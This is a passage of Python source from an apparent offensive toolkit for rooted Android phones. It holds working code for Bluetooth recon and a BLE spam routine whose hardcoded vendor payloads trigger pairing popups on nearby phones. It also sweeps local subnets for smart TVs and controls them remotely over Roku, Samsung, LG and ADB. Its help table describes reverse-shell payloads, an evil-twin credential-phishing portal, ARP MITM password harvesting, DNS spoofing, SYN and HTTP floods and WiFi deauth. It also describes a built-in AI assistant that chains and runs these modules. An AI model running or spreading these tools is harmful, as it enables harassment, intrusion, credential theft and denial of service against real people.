        for key in ("state", "address", "name"):
            mm = re.search(r"^\s*%s:\s*(.+)$" % key, out, re.M)
            if mm:
                label = "adapter %s" % key if key != "name" else "adapter name"
                emit("%-12s %s" % (label, mm.group(1).strip()), "info")
        block = re.search(r"Bonded devices:\s*\n(.*?)(?:\n\s*\n|\n\S)", out, re.S)
        if block:
            emit("--- bonded devices ---", "info")
            total += _bt_parse_lines(block.group(1), emit, "bonded")
    if enabled is False:
        emit("adapter is off - btpower action=on enables it", "info")
    if _have("bluetoothctl"):
        emit("--- live scan via bluetoothctl ---", "info")
        rc, out2, err = _run_sh("timeout %d bluetoothctl --timeout %d scan on" % (seconds + 4, seconds),
                                root=True, timeout=seconds + 10)
        total += _bt_parse_lines(out2, emit, "bt")
    elif _have("hcitool"):
        emit("--- live scan via hcitool ---", "info")
        rc, out2, err = _run_sh("timeout %d hcitool lescan --duplicates" % seconds, root=True,
                                timeout=seconds + 5)
        total += _bt_parse_lines(out2, emit, "ble")
    else:
        emit("live scan needs bluez (pkg install bluez) - bonded list above is from the system", "info")
    emit("devices found: %d" % total, "ok" if total else "err")

def t_btpower(cfg, emit):
    action = (cfg.get("action", "status") or "status").strip().lower()
    if action not in ("on", "off", "status", "enable", "disable"):
        emit("action must be on/off/status", "err")
        return
    if action == "status":
        rc, out, err = _run_sh("dumpsys bluetooth_manager", root=True, timeout=15)
        m = re.search(r"enabled:\s*(true|false)", out or "")
        if not m:
            emit("cannot read adapter state (root required)", "err")
            return
        emit("bluetooth is %s" % ("ON" if m.group(1) == "true" else "OFF"), "ok")
        return
    if not _is_root():
        emit("root required to toggle bluetooth", "err")
        return
    word = "enable" if action in ("on", "enable") else "disable"
    rc, out, err = _run_sh("svc bluetooth %s" % word, root=True, timeout=20)
    time.sleep(2)
    rc, out2, _ = _run_sh("dumpsys bluetooth_manager", root=True, timeout=15)
    m = re.search(r"enabled:\s*(true|false)", out2 or "")
    state = m.group(1) if m else "unknown"
    emit("svc bluetooth %s -> enabled: %s" % (word, state), "ok" if state != "unknown" else "err")

def t_btconnect(cfg, emit):
    mac = cfg.get("mac", "").strip().lower()
    action = (cfg.get("action", "connect") or "connect").strip().lower()
    if not _BT_MAC.fullmatch(mac):
        emit("mac must be aa:bb:cc:dd:ee:ff", "err")
        return
    if not _have("bluetoothctl"):
        emit("bluetoothctl not installed (pkg install bluez)", "err")
        return
    if action not in ("pair", "connect", "trust", "remove", "info"):
        emit("action must be pair/connect/trust/remove/info", "err")
        return
    if action == "info":
        rc, out, err = _run_sh("bluetoothctl info %s" % mac, root=True, timeout=20)
    else:
        script = "pair %s\n" % mac if action == "pair" else ""
        if action == "connect":
            script = "connect %s\n" % mac
        if action == "trust":
            script = "trust %s\n" % mac
        if action == "remove":
            script = "remove %s\n" % mac
        rc, out, err = _run_sh("printf '%s' | bluetoothctl --timeout 30" % script.replace("'", "'\\''"),
                               root=True, timeout=45)
        if rc != 0 and _have("btmgmt"):
            rc, out, err = _run_sh("btmgmt %s %s" % (action, mac), root=True, timeout=45)
    text = (out or "") + "\n" + (err or "")
    got = False
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        emit(line, "out")
        if any(k in line.lower() for k in ("successful", "connected", "paired", "trusted", "not available", "failed")):
            got = True
    emit("%s %s %s" % (action, mac, "done" if got else "no confirmation"), "ok" if got else "err")

_BT_ADV = {
    "apple": "1e ff 4c 00 07 19 07 01 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00",
    "samsung": "1b ff 75 00 01 00 02 00 01 01 ff 00 00 00 00 00 00 00 00 00 00 00 00",
    "google": "16 16 2c fe 00 03 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00",
    "windows": "0e ff 06 00 03 00 80 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00",
}
_BT_FLAGS = "02 01 06"

def t_btspam(cfg, emit):
    if not _need_root("btspam", cfg, emit):
        return
    iface = cfg.get("iface", "").strip() or "hci0"
    kind = (cfg.get("type", "all") or "all").strip().lower()
    seconds = _intval(cfg, "seconds", 30, 5, 1800)
    if not _have("hcitool"):
        emit("hcitool missing (pkg install bluez)", "err")
        return
    kinds = list(_BT_ADV) if kind == "all" else [kind]
    for k in kinds:
        if k not in _BT_ADV:
            emit("unknown type %s (apple/samsung/google/windows/all)" % k, "err")
            return
    _run_sh("hciconfig %s up" % iface, root=True, timeout=10)
    rc, out, err = _run_sh("hciconfig %s" % iface, root=True, timeout=10)
    emit("hci %s: %s" % (iface, (out.splitlines()[0] if out else "unknown")), "info")
    params = "20 00 20 00 00 00 00 00 00 00 00 00 00 07 00"
    _run_sh("hcitool -i %s cmd 0x08 0x0006 %s" % (iface, params), root=True)
    emit("cycling %s advertising payloads for %ds" % (",".join(kinds), seconds), "ok")
    stop = time.time() + seconds
    sent = 0
    try:
        while time.time() < stop:
            for k in kinds:
                data = (_BT_FLAGS + " " + _BT_ADV[k]).split()
                n = len(data) // 2
                _run_sh("hcitool -i %s cmd 0x08 0x0008 %02x %s" % (iface, n, " ".join(data)),
                        root=True, timeout=6)
                _run_sh("hcitool -i %s cmd 0x08 0x000a 01" % iface, root=True, timeout=6)
                sent += 1
                if sent % 20 == 0:
                    emit("advertisements pushed: %d" % sent, "info")
            time.sleep(0.15)
    finally:
        _run_sh("hcitool -i %s cmd 0x08 0x000a 00" % iface, root=True, timeout=6)
    emit("spam complete. %d advertising sets" % sent, "ok")

def _local_subnet():
    rc, out, _ = _run_sh("ip -o -4 addr show", timeout=8)
    for line in (out or "").splitlines():
        m = re.search(r"inet (\d+\.\d+\.\d+)\.\d+/\d+", line)
        if m and not m.group(1).startswith("127"):
            return m.group(1) + ".0/24"
    return None

def _tv_identify(ip, port):
    if port == 8060:
        st, hdr, body, _ = http_req("http://%s:8060/query/device-info" % ip, timeout=2)
        if st == 200:
            text = (body or b"").decode("latin1", "replace")
            n = re.search(r"<friendly-device-name>([^<]+)", text)
            m = re.search(r"<model-name>([^<]+)", text)
            return "roku", (n.group(1) if n else "Roku") + " / " + (m.group(1) if m else "?")
    if port == 8001:
        st, hdr, body, _ = http_req("http://%s:8001/api/v2/" % ip, timeout=2)
        if st == 200:
            text = (body or b"").decode("latin1", "replace")
            n = re.search(r'"name"\s*:\s*"([^"]+)"', text)
            return "samsung", n.group(1) if n else "Samsung TV"
    if port in (3000, 5555, 8009):
        try:
            s = socket.create_connection((ip, port), timeout=1.5)
            s.settimeout(0.8)
            try:
                banner = s.recv(64)
            except Exception:
                banner = b""
            s.close()
        except Exception:
            return "none", ""
        if port == 3000:
            return "lg", "LG webOS"
        if port == 5555:
            return "adb", "Android TV / ADB"
        return "cast", "Chromecast / Google TV"
    return "tv", "unknown"

def t_tvscan(cfg, emit):
    subnet = cfg.get("subnet", "").strip() or _local_subnet()
    if not subnet:
        emit("cannot detect subnet - pass subnet=192.168.1.0/24", "err")
        return
    try:
        net = ipaddress.ip_network(subnet, strict=False)
    except Exception as e:
        emit("bad subnet: %s" % e, "err")
        return
    targets = [str(h) for h in net.hosts()]
    if len(targets) > 1024:
        emit("subnet too large (max /22)", "err")
        return
    ports = [8060, 8001, 3000, 5555, 8009]
    emit("tv sweep %s  (%d hosts, %d ports)" % (subnet, len(targets), len(ports)), "info")
    found = []

    def probe(ip):
        for p in ports:
            s = socket.socket()
            s.settimeout(0.35)
            try:
                if s.connect_ex((ip, p)) == 0:
                    s.close()
                    kind, name = _tv_identify(ip, p)
                    return ip, p, kind, name
            except Exception:
                pass
            finally:
                try:
                    s.close()
                except Exception:
                    pass
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=96) as pool:
        for res in pool.map(probe, targets):
            if res:
                ip, port, kind, name = res
                found.append(res)
                emit("%-15s :%-5d %-8s %s" % (ip, port, kind, name), "ok")
    emit("devices found: %d" % len(found), "ok" if found else "err")

def _wol(mac):
    hexs = re.sub(r"[^0-9a-fA-F]", "", mac or "")
    if len(hexs) != 12:
        return False
    payload = b"\xff" * 6 + bytes.fromhex(hexs) * 16
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        s.settimeout(2)
        for port in (9, 7):
            s.sendto(payload, ("255.255.255.255", port))
        s.close()
        return True
    except Exception:
        return False

_ROKU_KEYS = {
    "on": "Power", "off": "Power", "power": "Power",
    "volup": "VolumeUp", "voldown": "VolumeDown", "mute": "VolumeMute",
    "home": "Home", "back": "Back", "up": "Up", "down": "Down",
    "left": "Left", "right": "Right", "ok": "Select", "select": "Select",
    "netflix": "Netflix", "youtube": "YouTube", "info": "Info", "input": "InputHDMI1",
    "play": "Play", "pause": "Play", "replay": "InstantReplay",
}
_SAMSUNG_KEYS = {
    "on": "KEY_POWER", "off": "KEY_POWER", "power": "KEY_POWER",
    "volup": "KEY_VOLUP", "voldown": "KEY_VOLDOWN", "mute": "KEY_MUTE",
    "home": "KEY_HOME", "back": "KEY_RETURN", "up": "KEY_UP", "down": "KEY_DOWN",
    "left": "KEY_LEFT", "right": "KEY_RIGHT", "ok": "KEY_ENTER", "select": "KEY_ENTER",
    "netflix": "KEY_NETFLIX", "youtube": "KEY_YOUTUBE", "info": "KEY_INFO",
    "input": "KEY_HDMI", "play": "KEY_PLAY", "pause": "KEY_PAUSE",
}
_ADB_KEYS = {
    "on": 26, "off": 26, "power": 26, "volup": 24, "voldown": 25, "mute": 164,
    "home": 3, "back": 4, "up": 19, "down": 20, "left": 21, "right": 22,
    "ok": 23, "select": 23, "netflix": 3, "youtube": 3, "info": 165, "input": 178,
    "play": 126, "pause": 127,
}

class _WS:
    def __init__(self, host, port, path, timeout=4):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        key = base64.b64encode(os.urandom(16)).decode()
        req = ("GET %s HTTP/1.1\r\nHost: %s:%d\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
               "Sec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n\r\n" % (path, host, port, key))
        self.sock.sendall(req.encode())
        self.sock.recv(2048)

    def send(self, text):
        data = text.encode()
        head = bytearray([0x81])
        mask = os.urandom(4)
        n = len(data)
        if n < 126:
            head.append(0x80 | n)
        elif n < 65536:
            head.append(0x80 | 126)
            head += struct.pack("!H", n)
        else:
            head.append(0x80 | 127)
            head += struct.pack("!Q", n)
        head += mask
        self.sock.sendall(bytes(head) + bytes(b ^ mask[i % 4] for i, b in enumerate(data)))

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass

def _tv_roku(ip, key):
    return http_req("http://%s:8060/keypress/%s" % (ip, key), method="POST", timeout=4)[0] in (200, 204)

def _tv_samsung(ip, key, emit):
    name = base64.b64encode(b"CyberKit").decode()
    path = "/api/v2/channels/samsung.remote.control?name=" + urllib.parse.quote(name)
    ws = _WS(ip, 8001, path)
    try:
        ws.send('{"method":"ms.remote.control","params":{"Cmd":"Click","DataOfCmd":"%s","Option":"false","TypeOfRemote":"SendRemoteKey"}}' % key)
        time.sleep(0.4)
        return True
    finally:
        ws.close()

def _tv_lg(ip, action, emit):
    uri = {
        "on": "ssap://system/turnOff", "off": "ssap://system/turnOff",
        "volup": "ssap://audio/volumeUp", "voldown": "ssap://audio/volumeDown",
        "mute": "ssap://audio/setMute", "home": "ssap://system/turnOff",
        "netflix": "ssap://system.launcher/launch",
        "youtube": "ssap://system.launcher/launch",
    }.get(action)
    if not uri:
        return False
    ws = _WS(ip, 3000, "/")
    try:
        payload = {"id": "ck", "type": "request", "uri": uri}
        if action == "mute":
            payload["payload"] = {"mute": True}
        if action in ("netflix", "youtube"):
            payload["payload"] = {"id": "netflix" if action == "netflix" else "youtube.leanback.v4"}
        ws.send(json.dumps(payload))
        time.sleep(0.4)
        return True
    finally:
        ws.close()

def _tv_adb(ip, keycode, emit):
    if not _have("adb"):
        return False
    rc, out, err = _run_sh("adb connect %s:5555" % ip, timeout=15)
    if "connected" not in (out + err).lower():
        return False
    rc, out, err = _run_sh("adb -s %s:5555 shell input keyevent %d" % (ip, keycode), timeout=15)
    return rc == 0

def t_tvctl(cfg, emit):
    ip = cfg.get("ip", "").strip()
    mac = cfg.get("mac", "").strip()
    action = (cfg.get("action", "info") or "info").strip().lower()
    method = (cfg.get("method", "auto") or "auto").strip().lower()
    if not ip:
        emit("target ip required (run tvscan first)", "err")
        return
    if action == "on" and mac:
        ok = _wol(mac)
        emit("wake-on-lan %s %s" % (mac, "sent" if ok else "failed"), "ok" if ok else "err")
        if method == "wol":
            return
    if action == "info":
        hits = 0
        for port, name in ((8060, "roku"), (8001, "samsung"), (3000, "lg"), (5555, "adb"), (8009, "cast")):
            kind, desc = _tv_identify(ip, port)
            if kind == name:
                hits += 1
                emit("%s  %s  port %d" % (name.upper(), desc, port), "ok")
        emit("device protocols found: %d" % hits, "ok" if hits else "err")
        return
    if action not in _ROKU_KEYS:
        emit("unknown action (on/off/volup/voldown/mute/home/back/up/down/left/right/ok/netflix/youtube/input/info)", "err")
        return
    kinds = [method] if method in ("roku", "samsung", "lg", "adb") else ["roku", "samsung", "lg", "adb"]
    for kind in kinds:
        try:
            if kind == "roku" and _tv_roku(ip, _ROKU_KEYS[action]):
                emit("roku: %s ok" % action, "ok")
                return
            if kind == "samsung" and _tv_samsung(ip, _SAMSUNG_KEYS[action], emit):
                emit("samsung: %s ok" % action, "ok")
                return
            if kind == "lg" and _tv_lg(ip, action, emit):
                emit("lg webos: %s ok" % action, "ok")
                return
            if kind == "adb" and _tv_adb(ip, _ADB_KEYS[action], emit):
                emit("adb: %s ok" % action, "ok")
                return
        except Exception as e:
            emit("%s path failed: %s" % (kind, e), "out")
    emit("no protocol accepted the command (pair the TV / enable network control)", "err")

# --------------------------------------------------------------------------------------
# module help — shown in the UI (?) and by: python3 cyberkit.py help <module>
# --------------------------------------------------------------------------------------
HELP = {
    "portscan": "TCP connect scan over a port range or list. No root needed, accurate, but noisier than a SYN scan. ports accepts 1-1024 or 22,80,443.",
    "banner": "Connects to one TCP port and reads the service banner, then guesses daemon and version from the text. Run it right after portscan.",
    "tls": "Pulls the X.509 certificate from a TLS port: subject, issuer, SAN names, validity, protocol and cipher. Flags expired or self-signed certs.",
    "cidr": "Sweeps a subnet. Blank ports does PTR/host discovery; with ports set it probes every host on those ports. Threaded.",
    "reverseip": "Reverse DNS (PTR) lookup for a single address. Shows the hostname the owner or ISP publishes for it.",
    "subenum": "Resolves common subdomains against a domain. Blank wordlist uses the built-in list; pass a file for a bigger run.",
    "dns": "Raw UDP DNS query for A/AAAA/MX/NS/TXT without external libraries. Uses 8.8.8.8 unless changed in code.",
    "dnsxfr": "Asks the zone nameserver for a full AXFR zone transfer. Misconfigured servers hand over every record at once.",
    "takeover": "Checks whether a CNAME points at a dead SaaS host that someone else can re-register - the classic subdomain takeover.",
    "whois": "Queries the registry WHOIS server for registration data: registrar, dates, nameservers and status.",
    "http": "Fetches a URL and prints status, headers and the start of the body. Base request used by most web modules.",
    "secheaders": "Audits response headers: HSTS, CSP, X-Frame-Options, X-Content-Type-Options, referrer policy, CORS and info leaks.",
    "methods": "Probes which HTTP verbs the server allows (OPTIONS, TRACE, PUT, DELETE). TRACE and PUT are the interesting ones.",
    "sqli": "Sends error-based and time-based SQL injection payloads to a parameter and reports SQL errors or response delays.",
    "xss": "Injects a set of XSS payloads into a parameter and checks whether they come back unescaped.",
    "lfi": "Tests path traversal and local file inclusion payloads (../, encoded, php://filter) against a parameter.",
    "dirbrute": "Requests common admin, backup and config paths and reports anything that is not 404. Built-in list or your own.",
    "fuzz": "Replaces FUZZ in the URL with each word from a wordlist and reports differing status codes and body lengths.",
    "jwt": "Decodes a JWT header and payload and flags alg=none or a missing signature - instant auth bypass candidates.",
    "hashid": "Identifies a hash by length and character set (MD5, SHA-1/256/512, bcrypt, NTLM and more).",
    "hashcrack": "Dictionary attack against MD5/SHA-1/SHA-256/SHA-512 using a wordlist. Blank uses the built-in list.",
    "hashgen": "Hashes one string with eight algorithms at once so you can compare it to a captured hash.",
    "encode": "Encodes or decodes base64, hex, URL, ROT13 and binary. Used for payload preparation.",
    "rot": "Prints all 26 Caesar shifts of a string.",
    "xor": "XORs text with a key, or brute-forces every single-byte key and shows readable results.",
    "passgen": "Generates cryptographically random passwords with a given count and length.",
    "wordlist": "Generates every combination from a charset between min and max length. Can write the result to a file.",
    "payload": "Prints reverse-shell one-liners for bash, python, perl, php, nc and PowerShell with your host and port.",
    "wifi": "Shows Android WiFi scan results (SSID, BSSID, signal, security) through the cmd wifi shell interface.",
    "waf": "Fingerprints the WAF in front of a site from headers, cookies and block pages, and measures how it blocks.",
    "techfp": "Identifies CMS, framework, server and JS libraries from headers, cookies, HTML and asset paths.",
    "fullscan": "Runs headers, tech, WAF, CORS, cookies, robots and redirect checks in one pass and prints a combined report.",
    "redirect": "Injects open-redirect payloads into a parameter and follows the Location header to confirm.",
    "ssrf": "Sends internal and cloud-metadata URLs to a parameter and looks for reflected metadata or timing differences.",
    "crlf": "Injects CR/LF sequences into a parameter to test response splitting and header injection.",
    "cmdi": "Time-based command injection probe: appends sleep/ping payloads and measures the response delay.",
    "cors": "Checks whether the server reflects arbitrary Origins and whether credentials are allowed with them.",
    "cookies": "Audits Set-Cookie flags: HttpOnly, Secure, SameSite, domain scope and expiry.",
    "graphql": "Tests whether GraphQL introspection is enabled and reports how much schema it exposes.",
    "jsapi": "Downloads the page JavaScript and extracts API paths, endpoints and keys with regexes.",
    "emailsec": "Checks SPF and DMARC DNS records and rates the domain email spoofing posture.",
    "robots": "Fetches robots.txt, sitemap.xml and security.txt and lists the paths they expose.",
    "tlsscan": "Tries each TLS version (1.0 to 1.3) against the port and reports which ones the server still accepts.",
    "loadtest": "Bounded throughput test limited to loopback/private hosts. Reports requests, RPS, average and p95 latency.",
    "wifiatk": "Creates a monitor interface and injects 802.11 deauth frames at a BSSID or broadcast. Needs root and a driver with monitor mode + injection.",
    "handshake": "Sniffs EAPOL frames on a monitor interface and writes them to a pcap for offline cracking. Needs root and monitor mode.",
    "wpacrack": "Offline WPA/WPA2 cracker: extracts the 4-way handshake or PMKID from a pcap and tests words with PBKDF2 + MIC verification.",
    "wpspin": "Derives default WPS PINs from a BSSID using common vendor algorithms and the WPS checksum. Runs reaver if installed.",
    "wifikeys": "Reads the Android WiFi stores as root and prints every saved SSID with its PSK.",
    "eviltwin": "Serves a captive-portal login page that logs every email/password submitted, branded with the SSID. Point a rogue AP at it.",
    "softap": "Starts a REAL WiFi access point on the phone radio, visible in the WiFi list of nearby phones and laptops. Android tethering provides DHCP; cyberkit adds a captive DNS resolver and HTTP redirect to a test portal that stores nothing. AP+STA keeps the phone online. Needs root. action=probe checks support, action=status shows clients, action=stop shuts it down. Blank pass makes it open; blank ssid uses CyberKit_Test. Android hides its own AP from its own WiFi scan, so verify from a second phone/laptop. Client IP/MAC, DNS names and portal paths are appended to softap_hits.log.",
    "arpmitm": "Poisons ARP between a victim and the gateway, forwards traffic, and harvests HTTP Basic auth, form passwords and cookies. Restores the tables when done.",
    "dnsspoof": "Sniffs DNS queries on an interface and answers matching names with a forged IP in real time. Needs root.",
    "httpflood": "Keep-alive HTTP request storm with random User-Agent, X-Forwarded-For and cache-busting queries. Reports RPS and status codes.",
    "slowloris": "Opens many connections and sends headers slowly to exhaust the connection pool without finishing any request.",
    "synflood": "Raw spoofed-source SYN flood with computed IP/TCP checksums. Needs root; escalates through su automatically.",
    "tlsflood": "Repeated TLS handshakes abandoned mid-stream, exhausting CPU and session tables.",
    "smash": "Runs HTTP flood, slowloris, TLS flood and SYN flood against one target at the same time.",
    "smuggle": "Sends CL.TE, TE.CL and obfuscated Transfer-Encoding requests to detect HTTP request smuggling / desync.",
    "cachepoison": "Sends unkeyed headers (X-Forwarded-Host, X-Original-URL and friends) and checks whether the value is reflected and then served from cache.",
    "wafevade": "Runs one payload through twelve encodings (URL, double URL, hex, entities, UTF-16, null split, base64...) and reports which pass the WAF.",
    "bruteforce": "Form login brute force with CSRF hidden-field harvesting and redirect/length/marker success detection.",
    "sqlixt": "Automated UNION SQL injection: finds the column count, locates a string column, then dumps version, database, tables, columns and rows.",
    "shelllisten": "Listens for an incoming reverse shell, runs your command list and prints the output.",
    "btrecon": "Bluetooth recon: reads the Android Bluetooth stack for adapter state, address, name and every bonded device, then runs a live scan if bluez is installed.",
    "btpower": "Turns the Bluetooth adapter on or off, or reports its state. Uses svc bluetooth as root and verifies the result.",
    "btconnect": "Pairs, trusts, connects, removes or inspects a Bluetooth device by MAC using bluetoothctl, with btmgmt fallback. Works for audio, HID and serial devices.",
    "btspam": "Cycles fake BLE advertising payloads (Apple, Samsung, Google, Windows) that trigger pairing popups on nearby phones. Needs root and an HCI adapter.",
    "tvscan": "Sweeps the local subnet for smart TVs and streaming boxes: Roku ECP (8060), Samsung (8001), LG webOS (3000), ADB (5555), Chromecast (8009).",
    "tvctl": "Controls a TV: Wake-on-LAN power on, power, volume, mute, navigation and app keys via Roku ECP, Samsung WebSocket, LG webOS or ADB.",
    "flipper": "Status matrix for the Flipper Zero feature set on this phone: what is real hardware and what is an offline file codec. action=apps lists the modules. IR is the only transmitter this phone actually has; sub-ghz, 125 kHz RFID, NFC, iButton and GPIO have no accessible radio or port, so those modules read, validate, generate and analyse Flipper files without transmitting.",
    "ai": "Coder135, the built-in local operator assistant. It runs a GGUF model through llama.cpp on the phone CPU (Qwen2.5-0.5B Q4 by default, SmolLM2-135M Q4 as fallback) with no network calls and no external API, and the models can be embedded in this file so a copy of cyberkit ships with the AI already inside (bundle command, or ai action=bundle). It indexes every module: action=ask answers questions about the toolkit, action=explain describes one module, action=suggest turns a plain-language goal into an exact module call (and executes it with run=YES), action=op builds a whole ordered chain of module calls from a goal and runs it with run=YES, action=chat is a REPL, action=status reports model/binary/speed, action=models lists local gguf files, action=model pins or unpins the active model, action=offline proves the assistant path never leaves the device, action=bundle writes the standalone build. In the UI press ^A anywhere for the assistant console; it briefs you on every module you select, ^R runs its suggestion and ^Y runs the whole chain. Commands are built from the real registry defaults and your extracted targets, so it cannot invent flags.",
    "omni": "Omni Core: the persistent version of the assistant, built from the supplied omni_core/omni_lite/omni_train scripts. It keeps a SQLite brain at ~/.omni_core/omni_memory.db with memories, a knowledge base and conversation turns, plus an editable persona at persona.json. action=ask answers with your memories and knowledge injected; action=chat is a REPL; action=remember/recall/forget manage facts; action=learn/learn_file ingest text, code or whole directories; action=persona shows or edits name, owner, voice and traits; action=models lists every local gguf and marks the 9B mmproj projector; action=train builds a ChatML JSONL dataset plus an Axolotl config from all stored data; action=vision runs llama-mtmd-cli when a matching multimodal weights+projector pair exists. The supplied 596 MB DeepSeek 9B file is only the mmproj projector: it cannot load without the matching main gguf, and a Q8 9B model does not fit this phone's 3.7 GB RAM. Omni runs the same small local models as ai and never calls a network API.",
    "scriptscan": "Static analyzer for untrusted Python, JavaScript and zip drops. It walks a file or directory, hashes each sample, parses Python with ast to list imports, detects marshal/zlib/base64 loaders, dynamic exec/eval, anti-debug checks, Frida ports, high entropy and very long lines, classifies the family (DDoS, SMS flood, combo checker, mass report, token/cookie tool) and prints a PLAIN, REVIEW, SUSPICIOUS or QUARANTINE verdict. It never imports, executes or extracts the sample, so obfuscated loaders cannot run. Default path is the AntiGem uploads folder.",
    "combo": "Offline parser for email:password combo lists. action=stats reports line count, unique pairs, duplicates, malformed lines, short passwords and the top domains; action=dedupe writes a 0600 file with unique entries; action=domains ranks every domain. It never contacts a login endpoint, sends no requests and stores nothing outside the output file you choose.",
    "phonelab": "Normalizes and validates phone numbers for the supplied SMS/call scripts without sending anything. action=parse converts one number to E.164, detects the country from a built-in calling-code table and reports the national part; action=batch reads a file, counts valid and invalid numbers and groups them by country. No SMS, call, request or modem access is performed.",
    "ctrl": "Network access control over the devices on your OWN access point. It manages the network you already run, not the devices on it: action=status builds a live roster of every device on the AP and the LAN by merging the kernel ARP table, the neighbour table and the DHCP lease file, with the vendor guessed from the OUI; action=watch reports devices as they appear; action=block drops a device's traffic in a dedicated iptables chain (it keeps its WiFi association but goes dark); action=allow removes the block; action=isolate cuts a device off from the rest of the LAN while leaving its gateway reachable; action=quota caps its bandwidth; action=kick evicts it from the neighbour table; action=rules shows the current policy and action=flush clears it. Rules persist in ~/.cyberkit/acl.json. Needs root. This is router-side policy enforcement - cyberkit never touches a device's data, installs anything on it, or reaches past the network boundary.",
    "captive": "Shows the devices that joined your captive portal and their policy state, so you can see what connected and what you blocked. action=status lists every device seen on the AP with its vendor and whether it is allowed or blocked; action=list shows the enrolled roster. Identification only: the enrolment flow records no credentials and no device data beyond the MAC, address and hostname the network already exposes.",
    "ir": "Real infrared transmit through the Android consumer_ir HAL with a /dev/lirc0 pulse fallback, using the phone MTK PWM IR LED. Encodes NEC, NECext, Samsung32, SIRC/SIRC15/SIRC20, JVC and RC5, and sends raw timings from Flipper .ir files. action=probe reports the driver, emitter, pulse and carrier support and whether receive exists. action=button uses built-in Samsung/LG/Sony maps, action=file plays entries from a .ir file, and action=universal sweeps 137 power codes from the bundled Flipper tv.ir database. Flipper IR databases are in ~/cyberkit/ir (tv, audio, projector, ac) - use action=file file=ir/tv.ir button=Power to sweep every matching code. Needs root.",
    "subghz": "The phone has no sub-GHz radio, so this cannot transmit or receive 315/433/868/915 MHz. It parses Flipper .sub key and RAW files, shows frequency/preset/protocol/key/TE, estimates the timing unit and bit count of RAW captures, and generates Princeton-style key files. Use it to inspect captures, prepare files for a real Flipper, or document a signal.",
    "rfid": "The phone has no 125 kHz coil. This module decodes EM4100 ids from hex or .rfid files, prints the 40-bit value and the common facility/card split, emits a T5577 block template, and builds .rfid key files. Cloning a badge needs a dedicated writer.",
    "nfc": "Android does not expose raw NFC frames to shell or Python on this build (no nfc service or device node), so live read and emulate are not possible. action=status probes the feature and device nodes, action=keys prints a MIFARE Classic dictionary, action=ndef builds text/URI NDEF messages, action=parse reads .nfc files and action=gen writes a Mifare Classic 1K template.",
    "ibutton": "The phone has no 1-Wire port. This module computes the Dallas/Maxim CRC8, validates .ibtn files, and generates Dallas key files from a 7-byte serial. Cyfral and Metakom keys can be stored as generic .ibtn data.",
    "badusb": "Compiles DuckyScript into USB HID keyboard reports: modifiers, text, special keys, delays and built-in payloads. action=check reports the USB gadget state, action=compile writes a report stream, action=run types it into an existing /dev/hidg0 only after confirm=YES. It never reconfigures USB, because switching the gadget drops ADB and file transfer. On a stock ROM HID is usually not linked, so check first.",
    "gpio": "Prints the Flipper Zero 18-pin GPIO header and what each pin does, probes Android for any exposed GPIO chip or lines, and lists serial devices. A stock phone exposes no GPIO header, so this is a reference and port check rather than a live GPIO tool.",
}

# --------------------------------------------------------------------------------------
# --------------------------------------------------------------------------------------
# v3.2 — real soft AP (Android tethering radio) + captive-portal test page
# --------------------------------------------------------------------------------------
_SOFTAP_DIR = os.path.dirname(os.path.abspath(__file__))
_SOFTAP_STATE = os.path.join(_SOFTAP_DIR, "softap.state")
_SOFTAP_STOP = os.path.join(_SOFTAP_DIR, "softap.stop")
_SOFTAP_PID = os.path.join(_SOFTAP_DIR, "softap_dnsmasq.pid")
_SOFTAP_LEASES = os.path.join(_SOFTAP_DIR, "softap_leases")
_SOFTAP_LOG = os.path.join(_SOFTAP_DIR, "softap_dnsmasq.log")
_SOFTAP_HITS = os.path.join(_SOFTAP_DIR, "softap_hits.log")


def _hit(emit, text):
    """append connection metadata to a review log; never credentials."""
    line = "%s %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), text)
    try:
        with open(_SOFTAP_HITS, "a") as f:
            f.write(line + "\n")
    except Exception:
        pass
    emit(text, "out")


def _ifaces():
    rc, out, _ = _run_sh("ls /sys/class/net", timeout=6)
    return set((out or "").split())


def _iface_ip(iface):
    rc, out, _ = _run_sh("ip -o -4 addr show dev %s" % iface, timeout=6)
    m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", out or "")
    return m.group(1) if m else None


def _udp_in_use(port):
    """read the kernel UDP table; true when something already owns the port."""
    rc, out, _ = _run_sh("cat /proc/net/udp", root=True, timeout=8)
    if rc == 0 and out:
        for line in out.splitlines()[1:]:
            parts = line.split()
            if len(parts) < 2:
                continue
            try:
                if int(parts[1].rsplit(":", 1)[1], 16) == port:
                    return True
            except Exception:
                pass
        return False
    rc, out, _ = _run_sh("netstat -lnup", root=True, timeout=8)
    return re.search(r":%d\s" % port, out or "") is not None


def _bind_udp(port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("0.0.0.0", port))
        return s
    except OSError:
        try:
            s.close()
        except Exception:
            pass
        return None


def _softap_page(ssid, ip):
    return """<!doctype html><html><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>%s</title>
<style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:radial-gradient(circle at 30%% 20%%,#123,#05070c 70%%);color:#dfe9f5;
font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif}
.card{width:min(92vw,380px);background:#0e1726;border:1px solid #1f3350;border-radius:16px;padding:26px;
box-shadow:0 20px 60px rgba(0,0,0,.55)}
.sig{width:44px;height:44px;border-radius:50%%;border:2px solid #35c07a;display:flex;
align-items:center;justify-content:center;color:#35c07a;font-weight:700;margin-bottom:16px}
h1{font-size:20px;margin:0 0 6px}p{line-height:1.5;color:#8fa3bd;font-size:14px;margin:0 0 18px}
b{color:#dfe9f5}button{width:100%%;padding:13px;border:0;border-radius:10px;background:#2f7cf6;color:#fff;
font-size:15px;font-weight:600}a{color:#5aa2ff}
.foot{margin-top:14px;font-size:12px;color:#5b6f88;text-align:center}
